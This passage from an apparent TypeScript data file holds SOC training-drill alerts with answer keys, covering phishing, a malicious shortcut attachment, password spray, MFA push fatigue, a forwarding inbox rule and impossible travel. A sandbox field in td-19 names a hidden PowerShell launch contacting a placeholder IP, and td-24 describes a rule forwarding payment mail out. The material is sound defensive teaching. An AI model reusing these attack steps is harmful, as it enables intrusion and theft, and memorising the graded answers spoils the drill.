    context: ['agrant is a Security Analyst; kb.kestrel.local is the internal knowledge base.'],
    answer: { verdict: 'false_positive', severity: 'informational', technique: 'T1190' },
    options: ['T1190', 'T1059', 'T1505.003', 'T1189'],
    evidence: [
      'The "SQL" is plain words in a search box: an analyst looking up how to write a query.',
      'No quotes, comments, UNION or other injection syntax; the page returned normal results.',
      'Internal user on the internal wiki, not an attacker probing a public app.',
    ],
    nextStep: 'Close as false positive. If it recurs, tune the signature to require injection syntax such as quotes or comment markers.',
    explain: 'Keyword signatures match text, not intent. The behaviour the rule wants (exploiting the app, T1190) did not happen, so this is a false positive. Compare with the path traversal alert, which was a real but failed attack.',
  },

  // ───────────────────────── Email ─────────────────────────
  {
    id: 'td-18',
    title: 'Credential phishing campaign, clicks observed',
    source: 'Email gateway · Phish URL detection (post-delivery)',
    category: 'email', difficulty: 1, time: '2026-09-15 08:12:00',
    fields: [
      ['from', '"WorkSuite Security" <no-reply@worksuite-login.example.net>'],
      ['reply_to', 'helpdesk@mailbox.example.net'],
      ['subject', 'Action required: your password expires today'],
      ['recipients', '37 (Finance, Sales, HR)'],
      ['url', 'https://worksuite-login.example.net/auth?u=<recipient>'],
      ['auth_results', 'spf=pass (example.net) dkim=none dmarc=none'],
      ['delivered', '37 / 37'],
    ],
    context: ['Proxy: 3 users visited the URL (bpatel, cflores, dkim); 1 POST to /auth from cflores.', 'Real WorkSuite sign-in is login.worksuite-mail.net.'],
    answer: { verdict: 'true_positive', severity: 'high', technique: 'T1566.002' },
    options: ['T1566.002', 'T1566.001', 'T1534', 'T1189'],
    evidence: [
      'Look-alike domain posing as the mail provider, with urgency in the subject.',
      'SPF "pass" only proves the attacker\'s own domain sent it; it says nothing about legitimacy.',
      'Three clicks and one form submission (POST), so at least one password is probably stolen.',
    ],
    nextStep: 'Purge the message from all 37 mailboxes, block the domain, reset cflores\'s password and revoke sessions, and check the other two clickers\' sign-ins.',
    explain: 'A link to a credential-harvesting page is T1566.002. Some teams map credential harvesting to T1598.003 (phishing for information) instead; either is defensible in a write-up. Severity is high, not medium, because a credential was likely submitted.',
  },
  {
    id: 'td-19',
    title: 'Password-protected archive containing a shortcut file',
    source: 'Email gateway · Sandbox verdict: malicious',
    category: 'email', difficulty: 2, time: '2026-09-15 11:27:40',
    fields: [
      ['from', 'accounting@vendor-billing.example.org (first-time sender)'],
      ['to', 'jmorales@kestreldynamics.com'],
      ['subject', 'RE: overdue invoice 44812'],
      ['attachment', 'Invoice_44812.zip (password in body: "4481")'],
      ['archive_contents', 'Invoice_44812.pdf.lnk'],
      ['sandbox', 'lnk → cmd /c powershell -w hidden …; contacts 203.0.113.140'],
      ['delivery', 'Delivered to inbox (encrypted archive bypassed inline scan)'],
    ],
    context: ['EDR: no execution of the .lnk on DEN-LT-1041 so far.'],
    answer: { verdict: 'true_positive', severity: 'medium', technique: 'T1566.001' },
    options: ['T1566.001', 'T1566.002', 'T1204.002', 'T1036.007'],
    evidence: [
      'A password-protected zip is a deliberate way to stop gateways scanning inside it.',
      'A shortcut file pretending to be a PDF, which the sandbox shows launching hidden PowerShell.',
      'A fake "RE:" reply from a first-time sender, aimed at Accounts Payable.',
    ],
    nextStep: 'Pull the message from the mailbox, block the sender and 203.0.113.140, and confirm with the EDR that nothing ran. Search for the same sender or hash in other mailboxes.',
    explain: 'The detection is the malicious attachment, T1566.001. T1204.002 (User Execution) only applies once someone opens it, and the EDR shows nobody has. That is also why severity is medium rather than high: delivered but not executed.',
  },
  {
    id: 'td-20',
    title: 'Phishing link detected: payroll login lure',
    source: 'Email gateway · Credential phish heuristic',
    category: 'email', difficulty: 1, time: '2026-09-15 13:00:05',
    fields: [
      ['from', '"Kestrel Payroll" <payroll-notice@phish-sim.example.com>'],
      ['recipients', '180 (All Staff, batch 2 of 4)'],
      ['subject', 'Your September pay statement is ready'],
      ['url', 'https://phish-sim.example.com/l/9c1e2?t=<token>'],
      ['header', 'X-Awareness-Campaign: KD-Q3-2026'],
      ['sending_ip', '198.51.100.73'],
    ],
    context: ['Security-awareness calendar: "Q3 phishing simulation, 15–17 Sep" (owner: Aisha Grant).', '198.51.100.73 is in the allowlisted range of the awareness-training vendor.'],
    answer: { verdict: 'benign_true_positive', severity: 'informational', technique: 'T1566.002' },
    options: ['T1566.002', 'T1566.001', 'T1534', 'T1204.002'],
    evidence: [
      'Campaign header, vendor sending range and the awareness calendar all match.',
      'The email really is a phishing lure, built on purpose by the company\'s own simulation.',
      'It is sent in batches to all staff, as the campaign plan describes.',
    ],
    nextStep: 'Confirm with the campaign owner, close as benign true positive, and do not purge the messages, which would ruin the exercise.',
    explain: 'The gateway correctly spotted a phish, so the detection was right, and the activity is authorized. Verify it with the campaign owner rather than trusting the header alone, because attackers can copy headers too.',
  },
  {
    id: 'td-21',
    title: 'User-reported phishing: password reset email',
    source: 'Phish report button · User submission',
    category: 'email', difficulty: 2, time: '2026-09-15 16:20:11',
    fields: [
      ['reported_by', 'hsato'],
      ['from', '"Kestrel HR" <hr-noreply@kestreldynamics.com>'],
      ['subject', 'Reset your PayStream password'],
      ['url', 'https://kestrel.paystream.example.com/reset?token=<one-time>'],
      ['auth_results', 'spf=pass dkim=pass (kestreldynamics.com) dmarc=pass'],
      ['received', '16:18:02'],
    ],
    context: ['PayStream portal audit log: password reset requested for hsato at 16:17:55 from the account\'s usual IP.', 'kestrel.paystream.example.com is the sanctioned payroll SaaS on the allowlist.'],
    answer: { verdict: 'false_positive', severity: 'informational', technique: 'T1566.002' },
    options: ['T1566.002', 'T1566.001', 'T1534', 'T1189'],
    evidence: [
      'The reset was requested from Hana\'s account, from the usual IP, seven seconds before the email arrived.',
      'SPF, DKIM and DMARC all pass for Kestrel\'s own domain, and the link goes to the sanctioned payroll portal.',
      'No look-alike domain, no unusual sender.',
    ],
    nextStep: 'Close as false positive, and thank Hana Sato for reporting: you want people to keep using the button.',
    explain: 'User reports are a detection source like any other, and many are false positives. Treat them with respect: a quick, friendly "this one is safe" keeps people reporting the ones that are not.',
  },

  // ───────────────────────── Identity & cloud ─────────────────────────
  {
    id: 'td-22',
    title: 'Password spray against Okta from one IP',
    source: 'Okta System Log · Many users, one source',
    category: 'identity', difficulty: 1, time: '2026-09-15 05:40:00',
    fields: [
      ['client_ip', '198.51.100.23'],
      ['event', 'user.session.start · FAILURE · INVALID_CREDENTIALS'],
      ['distinct_users', '46'],
      ['attempts_per_user', '1'],
      ['window', '11 min'],
      ['user_agent', 'python-requests/2.31.0'],
      ['successes_from_ip', '0'],
    ],
    context: ['198.51.100.23 is a hosting provider address, never seen for Kestrel before.'],
    answer: { verdict: 'true_positive', severity: 'medium', technique: 'T1110.003' },
    options: ['T1110.003', 'T1110.001', 'T1078.004', 'T1621'],
    evidence: [
      'One attempt each against many accounts, which stays under per-account lockout thresholds: the signature of a spray.',
      'A scripting library user agent from a hosting provider, not a person in a browser.',
      'No success from this IP, so there is no confirmed compromise.',
    ],
    nextStep: 'Block the IP, confirm none of the 46 accounts had a success from any new IP in the window, and check those accounts have MFA enrolled.',
    explain: 'Many users, one password each: spraying (T1110.003). One user, many passwords: guessing (T1110.001). Severity is medium because it is a real attack with no success yet; it rises to high the moment one attempt succeeds.',
  },
  {
    id: 'td-23',
    title: 'MFA push flood followed by approval',
    source: 'Okta System Log · Push fatigue pattern',
    category: 'identity', difficulty: 1, time: '2026-09-15 23:58:12',
    fields: [
      ['user', 'cflores@kestreldynamics.com'],
      ['client_ip', '203.0.113.77 (geo: outside US)'],
      ['events', '14 × user.mfa.okta_verify.deny_push in 9 min, then 1 × ALLOW'],
      ['after_approval', 'user.session.start SUCCESS → WorkSuite Mail, PayStream'],
      ['password_step', 'Correct password on every attempt'],
      ['device', 'New, unmanaged'],
    ],
    context: ['cflores is based in Phoenix; the last normal sign-in was 17:02 from the usual home IP.'],
    answer: { verdict: 'true_positive', severity: 'high', technique: 'T1621' },
    options: ['T1621', 'T1110.001', 'T1111', 'T1556.006'],
    evidence: [
      'The attacker already had the correct password; MFA was the only thing in the way.',
      'Fourteen denials in a row near midnight, then an approval: the user gave in to the prompts.',
      'Sign-in from a new unmanaged device abroad that went straight to mail and payroll.',
    ],
    nextStep: 'Clear sessions, reset the password, reset MFA factors, check the mailbox for new rules and payroll for bank-detail changes, and call the user on a known number.',
    explain: 'Bombarding someone with push prompts until they accept is T1621. Turning on number matching makes this much harder. The password was right on every attempt, so ask where it leaked from, such as an earlier phish.',
  },
  {
    id: 'td-24',
    title: 'Inbox rule forwards payment emails externally',
    source: 'WorkSuite Mail audit · New-InboxRule',
    category: 'identity', difficulty: 2, time: '2026-09-15 09:31:55',
    fields: [
      ['user', 'jmorales@kestreldynamics.com'],
      ['operation', 'New-InboxRule'],
      ['rule_name', '..'],
      ['conditions', 'SubjectOrBodyContainsWords: invoice, payment, wire, remittance'],
      ['actions', 'ForwardTo: ap-archive@mailbox.example.net; MarkAsRead: True; MoveToFolder: RSS Subscriptions'],
      ['client_ip', '192.0.2.140'],
      ['session', 'Started 09:12 from 192.0.2.140 after correct password + MFA approved'],
    ],
    context: ['jmorales normally signs in from 10.10.20.41 / Denver.', 'External auto-forwarding is not allowed by Kestrel policy.'],
    answer: { verdict: 'true_positive', severity: 'high', technique: 'T1114.003' },
    options: ['T1114.003', 'T1098.002', 'T1530', 'T1020'],
    evidence: [
      'A rule with a meaningless name ("..") that copies every payment email to an outside address.',
      'It also marks them read and hides them in RSS Subscriptions so the real user never notices.',
      'Created from an unfamiliar IP shortly after a new session started: classic business email compromise setup.',
    ],
    nextStep: 'Remove the rule, clear sessions, reset credentials and MFA, and warn Finance to verify any recent bank-detail change requests by phone.',
    explain: 'Auto-forwarding mail out is T1114.003. Hiding the messages is a second technique, T1564.008 Email Hiding Rules, worth adding to your notes. This is how attackers watch invoice threads before sending a fake "new bank details" email.',
  },
  {
    id: 'td-25',
    title: 'Impossible travel: Denver then Amsterdam in 12 minutes',
    source: 'Okta System Log · Velocity anomaly',
    category: 'identity', difficulty: 2, time: '2026-09-15 14:44:03',
    fields: [
      ['user', 'sturner@kestreldynamics.com'],
      ['signin_1', '14:31 · 10.10.20.50 via VPN gateway 198.51.100.10 · geo Denver, US'],
      ['signin_2', '14:43 · 198.51.100.200 · geo Amsterdam, NL'],
      ['mfa', 'satisfied (Okta Verify, number match) on both'],
      ['device_id', 'same managed device (DEN-LT-1050) on both'],
      ['asn_2', 'Kestrel secure web gateway provider'],
    ],
    context: ['198.51.100.200 is listed in the Okta network zone "Corp SWG egress".', 'The SWG provider routes some sessions through its EU nodes during load balancing.'],
    answer: { verdict: 'false_positive', severity: 'informational', technique: 'T1078.004' },
    options: ['T1078.004', 'T1133', 'T1110.003', 'T1550.004'],
    evidence: [
      'Both sign-ins come from the same managed laptop with number-matched MFA.',
      'The "Amsterdam" IP is the company\'s own web-gateway egress, listed as a corporate network zone.',
      'The user never left Denver; only the exit point of the traffic changed.',
    ],
    nextStep: 'Close as false positive and ask for the SWG egress zone to be excluded from velocity checks.',
    explain: 'Impossible-travel rules map to stolen cloud credentials (T1078.004). They are noisy because VPNs, proxies and mobile carriers move apparent location. Device ID and corporate IP ranges are the fastest way to settle it.',
  },
];

/** Which pack an alert ships in. 'generated' is the template-built practice
 *  pack (src/drill/generator), which is never part of DRILL_ALERTS. */
export type DrillPack = 'core' | 'endpoint' | 'network' | 'email' | 'identity' | 'cloud' | 'generated';
export const PACKS: { id: DrillPack; label: string }[] = [
  { id: 'core', label: 'Core set' },
  { id: 'endpoint', label: 'Endpoint pack' },
  { id: 'network', label: 'Network pack' },
  { id: 'email', label: 'Email pack' },
  { id: 'identity', label: 'Identity & cloud pack' },
  { id: 'cloud', label: 'Cloud & Kubernetes pack' },
  { id: 'generated', label: 'Generated practice' },
];
const packOf = (pack: DrillPack, alerts: DrillAlert[]): [string, DrillPack][] => alerts.map((a) => [a.id, pack]);
export const ALERT_PACK: Record<string, DrillPack> = Object.fromEntries([
  ...packOf('core', CORE_ALERTS), ...packOf('endpoint', ENDPOINT_ALERTS), ...packOf('network', NETWORK_ALERTS),
  ...packOf('email', EMAIL_ALERTS), ...packOf('identity', IDENTITY_ALERTS), ...packOf('cloud', CLOUD_ALERTS),
]);

/** All drill alerts, td-01 … td-111, in id order. */
export const DRILL_ALERTS: DrillAlert[] = [...CORE_ALERTS, ...ENDPOINT_ALERTS, ...NETWORK_ALERTS, ...EMAIL_ALERTS, ...IDENTITY_ALERTS, ...CLOUD_ALERTS]
  .sort((a, b) => Number(a.id.slice(3)) - Number(b.id.slice(3)));
